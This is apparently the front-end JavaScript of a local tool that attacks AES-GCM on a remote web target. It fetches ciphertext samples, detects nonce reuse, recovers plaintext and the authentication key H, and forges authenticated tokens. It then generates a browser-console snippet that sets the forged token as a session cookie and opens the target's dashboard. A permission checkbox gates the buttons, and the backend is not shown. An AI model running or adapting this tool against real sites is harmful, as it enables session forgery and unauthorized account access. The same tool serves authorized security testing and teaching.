(() => {
  "use strict";

  const $ = (id) => document.getElementById(id);
  let busy = false;
  let pollTimer = null;
  let verifyTouched = false;

  async function api(path, options = {}) {
    const response = await fetch(path, options);
    let data = {};
    try {
      data = await response.json();
    } catch {
      /* empty body */
    }
    if (!response.ok) {
      throw new Error(data.error || `HTTP ${response.status}`);
    }
    return data;
  }

  function esc(value) {
    return String(value ?? "").replace(/[&<>"']/g, (character) => {
      const map = {
        "&": "&amp;",
        "<": "&lt;",
        ">": "&gt;",
        '"': "&quot;",
        "'": "&#39;",
      };
      return map[character];
    });
  }

  function el(tag, className, text) {
    const node = document.createElement(tag);
    if (className) node.className = className;
    if (text !== undefined) node.textContent = text;
    return node;
  }

  function setStatus(text, className) {
    const pill = $("status-pill");
    pill.textContent = text;
    pill.className = `pill ${className}`;
  }

  function addLog(line) {
    const log = $("log");
    const prefix = log.textContent.trim() ? "\n" : "";
    log.textContent += prefix + line;
    log.scrollTop = log.scrollHeight;
  }

  function sampleReady(index) {
    return Boolean(
      $(`sample-${index}-nonce`).value.trim() && $(`sample-${index}-tag`).value.trim()
    );
  }

  function updateButtons() {
    const allowed = $("authorized").checked && !busy;
    const first = sampleReady(1);
    const both = first && sampleReady(2);
    $("auth-btn").disabled = !(allowed && first);
    $("nonce-btn").disabled = !(allowed && both);
    $("forge-btn").disabled = !(allowed && both);
    const hint = $("sample-hint");
    if (hint) {
      if (!first) {
        hint.textContent =
          "Step 1: click Fetch from target for Sample 1 first. Step 2: fetch Sample 2. Step 3: tick the permission box.";
      } else if (!both) {
        hint.textContent =
          "Sample 1 is ready. Click Fetch from target for Sample 2 to enable Nonce reuse and Forge tag.";
      } else if (!$("authorized").checked) {
        hint.textContent = "Step 2: tick the permission box to enable the analysis buttons.";
      } else {
        hint.textContent = "Ready. Choose Check authentication, Nonce reuse, or Forge tag.";
      }
    }
  }

  async function loadConfig() {
    try {
      const config = await api("/api/gcm/config");
      if (config.error) {
        $("target-summary").textContent = "config error";
        addLog(`Config error: ${config.error}`);
        return;
      }
      $("oracle-url").value = config.oracle_url || "";
      $("method").value = config.method || "POST";
      $("encoding").value = config.encoding || "hex";
      $("nonce-field").value = config.nonce_field || "nonce";
      $("ciphertext-field").value = config.ciphertext_field || "ciphertext";
      $("tag-field").value = config.tag_field || "tag";
      $("aad-field").value = config.aad_field || "aad";
      $("accepted-status").value = (config.accepted_status || []).join(", ");
      $("timeout").value = config.timeout ?? 10;
      $("retries").value = config.retries ?? 2;
      $("sample-url").value = config.sample_url || "";
      $("config-note").textContent = `Report: ${config.report_path}`;
      verifyTouched = false;
      syncVerifyDefault(true);
      targetSummary();
    } catch (error) {
      addLog(`Could not load configuration: ${error.message}`);
    }
  }

  function targetSummary() {
    try {
      const url = new URL($("oracle-url").value.trim());
      $("target-summary").textContent = url.origin;
    } catch {
      $("target-summary").textContent = "not set";
    }
  }

  function syncVerifyDefault(force = false) {
    if (!force && verifyTouched) return;
    try {
      const url = new URL($("oracle-url").value.trim());
      const base = url.pathname.replace(/\/[^/]*$/, "");
      $("verify-url").value = `${url.origin}${base}/dashboard`;
    } catch {
      /* the user is still typing */
    }
  }

  function collectOracle() {
    const url = $("oracle-url").value.trim();
    if (!url) throw new Error("GCM check endpoint URL is required");
    if (!/^https?:\/\//i.test(url)) {
      throw new Error("Endpoint must start with http:// or https://");
    }
    const codes = $("accepted-status")
      .value.split(/[,\s]+/)
      .filter(Boolean)
      .map(Number);
    if (!codes.length) throw new Error("Enter accepted status codes, for example: 200");
    if (codes.some((code) => !Number.isInteger(code) || code < 100 || code > 599)) {
      throw new Error("Status codes must be numbers between 100 and 599");
    }
    const timeout = Number($("timeout").value);
    if (!Number.isFinite(timeout) || timeout <= 0) {
      throw new Error("Timeout must be a positive number of seconds");
    }
    const retries = Number($("retries").value || 0);
    if (!Number.isInteger(retries) || retries < 0 || retries > 10) {
      throw new Error("Retries must be a whole number from 0 to 10");
    }
    return {
      url,
      method: $("method").value,
      encoding: $("encoding").value,
      nonce_field: $("nonce-field").value.trim(),
      ciphertext_field: $("ciphertext-field").value.trim(),
      tag_field: $("tag-field").value.trim(),
      aad_field: $("aad-field").value.trim(),
      accepted_status: codes,
      timeout,
      retries,
      sample_url: $("sample-url").value.trim() || undefined,
    };
  }

  function readSample(index) {
    const prefix = `sample-${index}`;
    return {
      nonce: $(`${prefix}-nonce`).value.trim(),
      ciphertext: $(`${prefix}-ciphertext`).value.trim(),
      tag: $(`${prefix}-tag`).value.trim(),
      aad: $(`${prefix}-aad`).value.trim(),
    };
  }

  function collectSamples(count) {
    const samples = [];
    for (let index = 1; index <= count; index += 1) {
      const sample = readSample(index);
      if (!sample.nonce || !sample.tag) {
        throw new Error(`Sample ${index} needs a nonce and a tag`);
      }
      samples.push(sample);
    }
    return samples;
  }

  function collectKnown() {
    const index = $("known-index").value;
    if (index === "") return null;
    const plaintext = $("known-plaintext").value;
    if (!plaintext) throw new Error("Enter the known plaintext or set it to none");
    return {
      known_index: Number(index),
      known_plaintext: plaintext,
      known_plaintext_encoding: $("known-encoding").value,
    };
  }

  async function fetchSample(index) {
    let oracle;
    try {
      oracle = collectOracle();
    } catch (error) {
      setStatus("Check target", "error");
      addLog(`Target settings: ${error.message}`);
      return;
    }
    const message = $(`sample-${index}-msg`).value;
    try {
      const data = await api("/api/gcm/sample", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ authorized: true, oracle, msg: message }),
      });
      $(`sample-${index}-nonce`).value = data.sample.nonce || "";
      $(`sample-${index}-ciphertext`).value = data.sample.ciphertext || "";
      $(`sample-${index}-tag`).value = data.sample.tag || "";
      $(`sample-${index}-aad`).value = data.sample.aad || "";
      addLog(`Fetched sample ${index} for message ${JSON.stringify(message)}`);
      updateButtons();
    } catch (error) {
      setStatus("Error", "error");
      addLog(`Could not fetch sample ${index}: ${error.message}`);
    }
  }

  function showProgress(show) {
    $("progress-card").classList.toggle("hidden", !show);
  }

  function hideResult() {
    $("result-card").classList.add("hidden");
  }

  async function startJob(kind) {
    if (busy || !$("authorized").checked) return;

    let oracle;
    let samples;
    let known;
    try {
      oracle = collectOracle();
      samples = collectSamples(kind === "auth" ? 1 : 2);
      known = collectKnown();
    } catch (error) {
      setStatus("Check input", "error");
      addLog(`Input: ${error.message}`);
      return;
    }

    const body = { authorized: true, oracle, samples, ...(known || {}) };
    if (kind === "forge") {
      body.payload = $("payload").value;
      body.verify_url = $("verify-url").value.trim();
      body.cookie_name = $("cookie-name").value.trim();
      body.verify_marker = $("verify-marker").value.trim();
      body.verify_status = Number($("verify-status").value) || 200;
    }

    busy = true;
    updateButtons();
    hideResult();
    showProgress(true);
    $("bar-fill").style.width = "0%";
    $("progress-text").textContent = "0%";
    $("phase").textContent = "Starting…";
    $("progress-message").textContent = "";
    setStatus("Running", "running");

    try {
      await api(`/api/gcm/${kind}`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(body),
      });
      startPolling();
    } catch (error) {
      busy = false;
      updateButtons();
      setStatus("Error", "error");
      showProgress(false);
      addLog(`Could not start job: ${error.message}`);
    }
  }

  function startPolling() {
    stopPolling();
    pollTimer = setInterval(poll, 800);
    poll();
  }

  function stopPolling() {
    if (pollTimer !== null) {
      clearInterval(pollTimer);
      pollTimer = null;
    }
  }

  async function poll() {
    let job;
    try {
      job = await api("/api/status");
    } catch (error) {
      stopPolling();
      busy = false;
      updateButtons();
      setStatus("Error", "error");
      addLog(`Lost contact with the local server: ${error.message}`);
      return;
    }
    if (!job || job.state === "idle") return;
    render(job);
    if (job.state !== "running") {
      stopPolling();
      busy = false;
      updateButtons();
    }
  }

  function phaseLabel(phase) {
    const labels = {
      starting: "Starting…",
      testing: "Testing tag verification",
      comparing: "Comparing nonces",
      forging: "Recovering H and forging",
    };
    return labels[phase] || "Working…";
  }

  function render(job) {
    const total = Number(job.total) || 0;
    const done = Number(job.done) || 0;
    const percent = total > 0 ? Math.min(100, Math.round((done / total) * 100)) : 0;

    $("bar-fill").style.width = `${percent}%`;
    $("progress-text").textContent = `${percent}% · ${job.probes || 0} probes`;
    $("phase").textContent = phaseLabel(job.phase);
    $("progress-message").textContent = job.message || "";

    if (Array.isArray(job.logs) && job.logs.length) {
      $("log").textContent = job.logs.join("\n");
      $("log").scrollTop = $("log").scrollHeight;
    }

    if (job.state === "running") {
      setStatus("Running", "running");
    } else if (job.state === "error") {
      setStatus("Error", "error");
      showResultError(job.error || "Unknown error");
    } else if (job.result) {
      renderResult(job);
    }
  }

  function showResultError(message) {
    setOutcome("ERROR", "error");
    const body = $("result-body");
    body.replaceChildren(el("p", "muted small", message));
    $("result-card").classList.remove("hidden");
  }

  function setOutcome(label, className) {
    const pill = $("outcome");
    pill.textContent = label;
    pill.className = `pill ${className}`;
  }

  function outcomeClass(outcome) {
    if (outcome === "SUCCESS") return "success";
    if (outcome === "FAILED") return "failed";
    return "unverified";
  }

  function evidenceList(items) {
    const list = el("ul", "evidence");
    for (const item of items || []) {
      list.append(el("li", null, String(item)));
    }
    return list;
  }

  function copyButton(value) {
    const button = el("button", "btn tiny secondary", "Copy");
    button.type = "button";
    button.addEventListener("click", async () => {
      try {
        await navigator.clipboard.writeText(value);
        button.textContent = "Copied";
      } catch {
        button.textContent = "Select manually";
      }
      setTimeout(() => {
        button.textContent = "Copy";
      }, 1400);
    });
    return button;
  }

  function tokenRow(token, hint) {
    const wrapper = el("div");
    wrapper.append(el("p", "muted small", hint));
    const row = el("div", "token-row");
    row.append(el("code", null, token), copyButton(token));
    wrapper.append(row);
    return wrapper;
  }

  function snippetRow(snippet, hint) {
    const wrapper = el("div");
    wrapper.append(el("p", "muted small", hint));
    const row = el("div", "token-row");
    row.append(el("code", "console-snippet", snippet), copyButton(snippet));
    wrapper.append(row);
    return wrapper;
  }

  function chromeConsoleSnippet(result) {
    const details = result.details || {};
    const cookieName = details.cookie_name || "gcm_session";
    const verifyUrl = details.verify_url || "";
    const secure = String(verifyUrl).startsWith("https://") ? "; Secure" : "";
    return (
      `document.cookie = "${cookieName}=${details.forged_token}; path=/${secure}; SameSite=Lax";\n` +
      `location.href = "${verifyUrl}";`
    );
  }

  function keyValues(entries) {
    const list = el("dl", "key-value");
    for (const [label, value] of entries) {
      if (value === undefined || value === null || value === "") continue;
      const item = el("div");
      item.append(el("dt", null, label), el("dd", null, String(value)));
      list.append(item);
    }
    return list;
  }

  function renderResult(job) {
    const result = job.result || {};
    setOutcome(result.outcome || "UNKNOWN", outcomeClass(result.outcome));
    setStatus(result.outcome || "Done", outcomeClass(result.outcome));
    const body = $("result-body");
    body.replaceChildren();

    body.append(
      el(
        "p",
        "muted small",
        `Website: ${result.website || ""} · Objective: ${result.objective || ""}`
      )
    );

    const details = result.details || {};

    if (Array.isArray(details.checks) && details.checks.length) {
      body.append(el("h3", null, "Authentication checks"));
      const list = el("ul", "verdict-list");
      for (const check of details.checks) {
        const item = el("li");
        const label = el("span", null, check.name);
        const verdict = el(
          "span",
          `verdict ${String(check.verdict || "").toLowerCase()}`,
          check.status_code ? `${check.verdict} · HTTP ${check.status_code}` : check.verdict
        );
        item.append(label, verdict);
        list.append(item);
      }
      body.append(list);
    }

    if (Array.isArray(details.recovered) && details.recovered.length) {
      body.append(el("h3", null, "Recovered plaintext"));
      for (const item of details.recovered) {
        body.append(
          tokenRow(
            item.plaintext,
            `Sample ${item.source} → sample ${item.target} (${item.plaintext_hex})`
          )
        );
      }
    }

    if (details.forged_token) {
      body.append(el("h3", null, "Forged authenticated message"));
      body.append(tokenRow(details.forged_token, "nonce.ciphertext.tag (hex)"));
      if (details.verify_url) {
        body.append(
          snippetRow(
            chromeConsoleSnippet(result),
            "Test it in Chrome: open the target site, press F12 → Console, paste this, then press Enter:"
          )
        );
      }
      body.append(
        keyValues([
          ["Recovered H", details.recovered_h],
          ["Oracle accepted", details.oracle_accepted],
          ["Verify URL", details.verify_url],
          ["Verify status", details.verify_status],
          ["Marker found", details.marker_found],
        ])
      );
    }

    body.append(el("h3", null, "Evidence"));
    body.append(evidenceList(result.evidence));

    if (result.report_path) {
      const row = el("div", "row");
      const link = el("a", "btn tiny ghost", "Download report");
      link.href = "/api/gcm/report?download=download";
      row.append(link);
      body.append(row);
    }

    $("result-card").classList.remove("hidden");
  }

  function init() {
    $("reload-config").addEventListener("click", () => loadConfig());
    $("authorized").addEventListener("change", updateButtons);
    $("oracle-url").addEventListener("input", () => {
      targetSummary();
      syncVerifyDefault();
    });
    $("verify-url").addEventListener("input", () => {
      verifyTouched = true;
    });
    $("auth-btn").addEventListener("click", () => startJob("auth"));
    $("nonce-btn").addEventListener("click", () => startJob("nonce-reuse"));
    $("forge-btn").addEventListener("click", () => startJob("forge"));
    $("sample-1-fetch").addEventListener("click", () => fetchSample(1));
    $("sample-2-fetch").addEventListener("click", () => fetchSample(2));
    for (const id of [
      "sample-1-nonce",
      "sample-1-tag",
      "sample-2-nonce",
      "sample-2-tag",
    ]) {
      $(id).addEventListener("input", updateButtons);
    }
    $("clear-log").addEventListener("click", () => {
      $("log").textContent = "";
    });
    loadConfig();
  }

  init();
})();
